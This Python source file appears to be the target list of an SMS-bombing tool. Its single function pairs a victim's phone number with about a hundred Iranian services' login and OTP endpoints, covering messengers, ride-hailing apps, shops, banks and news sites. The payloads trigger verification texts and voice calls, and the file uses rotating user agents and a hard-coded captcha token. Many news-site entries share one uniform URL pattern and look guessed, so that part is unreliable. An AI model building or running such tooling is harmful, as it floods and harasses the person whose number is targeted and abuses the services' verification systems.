import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

from user_agent import generate_user_agent

JSON_HEADERS = {
    "User-Agent": generate_user_agent(),
    "Accept": "application/json",
    "Content-Type": "application/json"
}

FORM_HEADERS = {
    "User-Agent": generate_user_agent(),
    "Accept": "application/json",
    "Content-Type": "application/x-www-form-urlencoded"
}


def get_services(number):
    n = number
    n0 = f"0{number}"
    n_plus = f"+98{number}"

    services = []

    def j(name, url, payload):
        services.append((name, "POST", url, payload, JSON_HEADERS.copy(), "json"))

    def custom_json(name, url, payload, headers):
        services.append((name, "POST", url, payload, headers, "json"))

    # ── Messaging ────────────────────────────────────────────

    j("shadmessenger", "https://shadmessenger12.iranlms.ir/",
        {"api_version": "3", "method": "sendCode", "data": {"phone_number": n, "send_type": "SMS"}})
    j("rubika", "https://messengerg2c4.iranlms.ir/",
        {"api_version": "3", "method": "sendCode", "data": {"phone_number": n, "send_type": "SMS"}})

    # ── Ride-sharing & Transport ─────────────────────────────

    j("tapsi", "https://tap33.me/api/v2/user",
        {"credential": {"phoneNumber": n0, "role": "PASSENGER"}})
    j("tapsi_driver", "https://api.tapsi.ir/api/v2.2/user",
        {"credential": {"phoneNumber": n0, "role": "DRIVER"}, "otpOption": "SMS"})
    j("snapp_digital", "https://digitalsignup.snapp.ir/oauth/drivers/api/v1/otp",
        {"cellphone": n})
    custom_json("snappexpress", "https://api.snapp.express/mobile/v4/user/loginMobileWithNoPass",
        {"cellphone": n},
        {"User-Agent": generate_user_agent(), "Accept": "application/json", "Content-Type": "application/json",
         "params": {"client": "PWA", "optionalClient": "PWA", "deviceType": "PWA",
                    "appVersion": "5.6.6", "optionalVersion": "5.6.6", "UDID": "bb65d956-f88b-4fec-9911-5f94391edf85"}})

    # ── E-commerce & Shopping ────────────────────────────────

    j("digikala", "https://api.digikala.com/v1/user/authenticate/", {"username": n0})
    j("digikala_forgot", "https://api.digikala.com/v1/user/forgot/check/", {"username": n0})
    j("digikalajet", "https://api.digikalajet.ir/user/login-register/", {"phone": n})
    j("bamilo", "https://api.bamilo.com/api/v1/user/otp", {"mobile": n0})
    j("sheypoor", "https://www.sheypoor.com/api/v10.0.0/auth/send", {"username": n0})
    j("divar", "https://api.divar.ir/v5/auth/authenticate", {"phone": n})
    j("torob", "https://api.torob.com/v1/auth/otp", {"phone": n0})
    j("alibaba", "https://ws.alibaba.ir/api/v3/account/mobile/otp", {"phoneNumber": n0})
    j("basalam", "https://auth.basalam.com/otp-request", {"mobile": n0, "client_id": 11})
    j("offdecor", "https://www.offdecor.com/index.php?route=account/login/sendCode", {"phone": n})
    j("harikashop", "https://harikashop.com/login?back=my-account",
        {"username": n0, "id_customer": "", "back": ["", "https://harikashop.com/login?back=my-account"],
         "firstname": "persian_string", "lastname": "persian_string", "password": "random_password", "action": "register", "ajax": "1"})
    j("sunnybook", "https://sunnybook.ir/Home/RegisterUser",
        {"name": "Mr", "password": "123456", "mobile": n})
    j("shimashoes", "https://shimashoes.com/api/customer/member/register/", {"email": n0})
    j("electrastore", "https://electrastore.ir/index.php?route=extension/module/websky_otp/send_code", {"telephone": n0})
    j("parkbag", "https://parkbag.com/fa/Account/RegisterOrLoginByMobileNumber",
        {"ReturnUrl": "https://parkbag.com/", "MobaileNumber": n})
    j("mahouney", "https://mahouney.com/fa/Account/RegisterOrLoginByMobileNumber",
        {"ReturnUrl": "https://mahouney.com/", "MobaileNumber": n0})
    j("hamrahsport", "https://hamrahsport.com/send-otp",
        {"cell": n, "name": "persian_string", "agree": "1", "send_otp": "1", "otp": ""})
    j("baradarantoy", "https://baradarantoy.ir/send_confirm_sms_ajax.php", {"user_tel": n0})
    j("badparak", "https://badparak.com/register/request_verification_code", {"mobile": n0})
    j("tajtehran", "https://tajtehran.com/RegisterRequest", {"mobile": n, "password": "mamad1234"})
    j("cheshmandazketab", "https://www.cheshmandazketab.ir/Register", {"phone": n0, "login": "1"})
    j("novinbook", "https://novinbook.com/index.php?route=account/phone", {"phone": n, "call": "yes"})
    j("novinonline", "https://api.novinonline.com/v1/auth/otp", {"phone": n0})

    # ── News & Media ─────────────────────────────────────────

    j("isna", "https://api.isna.ir/v1/auth/otp", {"phone": n0})
    j("yjc", "https://api.yjc.ir/v1/auth/otp", {"phone": n0})
    j("farsnews", "https://api.farsnews.com/v1/auth/otp", {"phone": n0})
    j("irna", "https://api.irna.ir/v1/auth/otp", {"phone": n0})
    j("entekhab", "https://api.entekhab.ir/v1/auth/otp", {"phone": n0})
    j("khabaronline", "https://api.khabaronline.ir/v1/auth/otp", {"phone": n0})
    j("mashreghnews", "https://api.mashreghnews.ir/v1/auth/otp", {"phone": n0})
    j("aftabir", "https://api.aftabir.com/v1/auth/otp", {"phone": n0})
    j("asriran", "https://api.asriran.com/v1/auth/otp", {"phone": n0})
    j("aftabnews", "https://api.aftabnews.ir/v1/auth/otp", {"phone": n0})
    j("basijnews", "https://api.basijnews.ir/v1/auth/otp", {"phone": n0})
    j("irinn", "https://api.irinn.ir/v1/auth/otp", {"phone": n0})
    j("varzesh3", "https://api.varzesh3.com/v1/auth/otp", {"phone": n0})
    j("ninety", "https://api.90.ir/v1/auth/otp", {"phone": n0})
    j("hamshahrionline", "https://api.hamshahrionline.ir/v1/auth/otp", {"phone": n0})
    j("shargh", "https://api.shargh.ir/v1/auth/otp", {"phone": n0})
    j("etelaateonline", "https://api.etelaateonline.com/v1/auth/otp", {"phone": n0})
    j("didiran", "https://api.didiran.ir/v1/auth/otp", {"phone": n0})
    j("parsine", "https://api.parsine.com/v1/auth/otp", {"phone": n0})
    j("ghalamnews", "https://api.ghalamnews.ir/v1/auth/otp", {"phone": n0})
    j("rokna", "https://api.rokna.net/v1/auth/otp", {"phone": n0})
    j("tabnak", "https://api.tabnak.ir/v1/auth/otp", {"phone": n0})
    j("mehrnews", "https://api.mehrnews.com/v1/auth/otp", {"phone": n0})
    j("bartarinha", "https://bartarinha.com/Advertisement/Users/RequestLoginMobile",
        {"mobileNo": n0, "X-Requested-With": "XMLHttpRequest"})

    # ── Gaming & Video Streaming ─────────────────────────────

    j("gamefa", "https://gamefa.com/?login=true", {"identifier": n})
    j("gamesara", "https://api.gamesara.com/v1/auth/otp", {"phone": n0})
    j("play_ir", "https://api.play.ir/v1/auth/otp", {"phone": n0})
    j("tankionline", "https://api.tankionline.com/v1/auth/otp", {"phone": n0})

    # ── Developer Platforms ──────────────────────────────────

    j("myket", "https://api.myket.ir/api/v1/user/otp", {"mobile": n0})

    # ── Finance & Banking ────────────────────────────────────

    j("sibbank", "https://api.sibbank.ir/v1/auth/login", {"phone_number": n0})
    j("zarinplus", "https://api.zarinplus.com/user/zarinpal-login", {"phone_number": f"98{n}"})
    j("mydigipay", "https://app.mydigipay.com/digipay/api/users/send-sms",
        {"cellNumber": n0, "device": {"deviceId": "a16e6255-17c3-431b-b047-3f66d24c286f",
         "deviceModel": "WEB_BROWSER", "deviceAPI": "WEB_BROWSER", "osName": "WEB"}})
    j("kilid", "https://server.kilid.com/global_auth_api/v1.0/authenticate/login/realm/otp/start",
        {"mobile": n, "realm": "PORTAL"})
    j("lendo", "https://api.lendo.ir/api/customer/auth/send-otp", {"mobile": n0})

    # ── Travel & Accommodation ───────────────────────────────

    j("jabama", "https://gw.jabama.com/api/v4/account/send-code", {"mobile": n0})
    j("trip_register", "https://gateway.trip.ir/api/registers", {"CellPhone": n})
    j("nobat", "https://nobat.ir/api/public/patient/login/phone", {"mobile": n})

    # ── VPN & Proxy ──────────────────────────────────────────

    j("iranproxy", "https://api.iranproxy.com/v1/auth/otp", {"phone": n0})

    # ── Voice Call OTP ───────────────────────────────────────

    j("digikalajet_call", "https://api.digikalajet.ir/user/login-register/voice-call/",
        {"phone": n, "g-recaptcha-response": "03AKH6MRGaYQlelcSA/R8S1u1DbQnaEvlsAB17X4IPxVLf9k40V1kgm28kvwcsPiye-TD72H51yuyJiJBjRoJOt87L0BWoXCik2pRRuadnOTo0hWs4fjbrly-RcXo_vvCdmffLRhrjYRf86SN4CuqXqnCSHhJ8sjRwNMTycjcL_uxpZd28V8XDX95BVUOFQzH6lvmeffiHI8KpAQr-8UWvRYjBhLfi-JwJK0BJGJt118q9Em7EMIwuN5kyUXMS2oBjORz2E_TPuVHjq65X_4oTRPxiN2-119XpYeB-AvwXk8q5v7rPunbt1JzUHM_6a_xCtjsFscBbBlpo-VJWzJWZVJpxl9CgZAx8I4bkEquhKjOghnK3mjil3TN2ColewBCGmCnCdNy0tdL6Q53_txJOUFORBx7KGjtV28-n5xkIaKw39r3EMwc__OhPe56LORbTCj6Zjt8uH4y4c03mVEkkoO5-huuxBNiz4_j440c3oAmuuB7A8P4-G2K5cJtDD-PHy1ZTH1WFdN0tJ_cox5-qXwXbOA1btJuJg9lvICRbCxHytO6rfeG39EX1X4VGR43brxzVliub0P9ZWDTJOwnWj6FUAesecp86hEA"})
    j("digikala_call", "https://api.digikala.com/v1/user/authenticate/",
        {"backUrl": "/", "username": n0, "otp_call": "true"})

    # ── Other Services ───────────────────────────────────────

    j("flightio", "https://app.flightio.com/bff/Authentication/CheckUserKey",
        {"userKey": n, "userKeyType": 1})
    j("mobit", "https://api.mobit.ir/api/web/v8/register/register", {"number": n0})
    j("novinparse", "https://novinparse.com/Page/PageAction.aspx",
        {"Action": "SendVerifyCode", "verifyCode": "", "repeatFlag": "true", "mobile": n0})
    j("manoshahr", "https://manoshahr.ir/jq.php",
        {"mobile": n0, "class_name": "public_login", "function_name": "sendCode"})
    j("sibche", "https://api.sibche.com/profile/sendCode", {"mobile": n0})
    j("hiword", "https://hiword.ir/wp-json/otp-login/v1/login", {"identifier": n})
    j("buskool", "https://buskool.com/api/v1/auth/send-otp", {"phone": n})
    j("see5", "https://crm.see5.net/api_ajax/sendotp.php", {"mobile": n, "action": "sendsms"})
    j("ifollow", "https://i.devslop.app/app/ifollow/api/otp.php/", {"number": n, "state": "number"})
    j("exo", "https://exo.ir/index.php?route=account/mobile_login", {"mobile_number": n})
    j("pakhsh", "https://www.pakhsh.shop/wp-admin/admin-ajax.php",
        {"action": "digits_check_mob", "countrycode": "+98", "mobileNo": n, "csrf": "fdaa7fc8e6",
         "login": "2", "username": "", "email": "", "captcha": "", "captcha_ses": "", "json": "1", "whatsapp": "0"})
    j("mobogift", "https://mobogift.com/signin", {"username": n})
    j("nikanbike", f"https://nikanbike.com/?rand={n}",
        {"controller": "authentication", "back": "my-account", "fc": "module", "ajax": "true",
         "module": "iverify", "phone_mobile": n0, "SubmitCheck": ""})
    j("dastaneman", "https://dastaneman.com/User/SendCode", {"mobile": "0098" + n})
    j("namava", "https://www.namava.ir/api/v1.0/accounts/registrations/by-phone/request", {"UserName": n_plus})
    j("technolife", "https://www.technolife.ir/shop",
        {"query": "query check_customer_exists($username: String ,$repeat:Boolean){ check_customer_exists(username: $username , repeat:$repeat){ result request_id } }",
         "variables": {"username": n0}, "g-recaptcha-response": ""})
    j("virgool", "https://virgool.io/api/v1.4/auth/verify", {"method": "phone", "identifier": n})
    j("limoome", "https://my.limoome.com/api/auth/login/otp", {"mobileNumber": n, "country": "1"})
    j("kanoonbook", "https://www.kanoonbook.ir/store/customer_otp", {"customer_username": n, "task": "customer_phone"})
    j("raghamapp", "https://web.raghamapp.com/api/users/code", {"phone": n})
    j("otaghak", "https://core.otaghak.com/odata/Otaghak/Users/SendVerificationCode", {"userName": n0})
    j("tikban", "https://tikban.com/Account/LoginAndRegister",
        {"phoneNumberCode": "+98", "CellPhone": n, "CaptchaKey": "null", "JustMobilephone": n.lstrip("0")})
    j("kasbinoapp", "https://kasbinoapp.ir/kasbinoEngine1/RequestC",
        {"p1001": n0, "p1002": "registerSms", "token": "e0d4cc39-b5d3-47ea-8ede-6ead5eed3b8a.e000af00-d00d-0da0-0f00-000d00000cc0", "RC": "7be86c2a5b54"})
    j("janebi", "https://janebi.com/signin?do", {"resend": n0})
    j("pinket", "https://pinket.com/api/cu/v2/phone-verification", {"phoneNumber": n0})
    j("twsms", "https://twsms.ir/client/register.php", {"mobile": n0, "agree": "agree", "sendsms": "1"})
    j("bikoplus", "https://bikoplus.com/account/check-phone-number", {"phoneNumber": n0})
    j("khodro45", "https://khodro45.com/api/v1/customers/otp/", {"mobile": n0})
    j("irantic", "https://www.irantic.com/api/login/request", {"mobile": n0})
    j("ehteraman", "https://api.ehteraman.com/api/request/otp", {"mobile": n0})
    j("iranamlaak", "https://api.iranamlaak.net/authenticate/send/otp/to/mobile/via/sms", {"AgencyMobile": n0})
    j("balad", "https://account.api.balad.ir/api/web/auth/login/", {"phone_number": n0, "os_type": "W"})
    j("tebinja", "https://www.tebinja.com/api/v1/users", {"username": n0})
    j("b2n", "https://b2n.ir/lib/phone.php", {"type": "1", "phone": n0})
    j("allinco", "https://allinco.ir/api/Users/signIn",
        {"deviceId": "86eb30f27c0b58bb", "hashCode": "Aq1/XpLps/v", "mobile": n0})
    j("baarbaanet", "https://baarbaanet.com/Barbanet/rest/pub/user/otp/send",
        {"mobile": n0, "viaSms": True, "viaEmail": False})
    j("bornosmode", "https://bornosmode.com/api/loginRegister/", {"mobile": n0, "withOtp": 1})

    # ── Custom Header Variants ───────────────────────────────

    custom_json("rubika_custom", "https://messengerg2c4.iranlms.ir/",
        {"api_version": "3", "method": "sendCode", "data": {"phone_number": n, "send_type": "SMS"}},
        {"User-Agent": generate_user_agent(), "Accept": "application/json", "Host": "messengerg2c4.iranlms.ir", "content-type": "text/plain"})
    custom_json("shadmessenger_custom", "https://shadmessenger12.iranlms.ir/",
        {"api_version": "3", "method": "sendCode", "data": {"phone_number": n, "send_type": "SMS"}},
        {"User-Agent": generate_user_agent(), "Accept": "application/json", "content-type": "text/plain"})

    return services
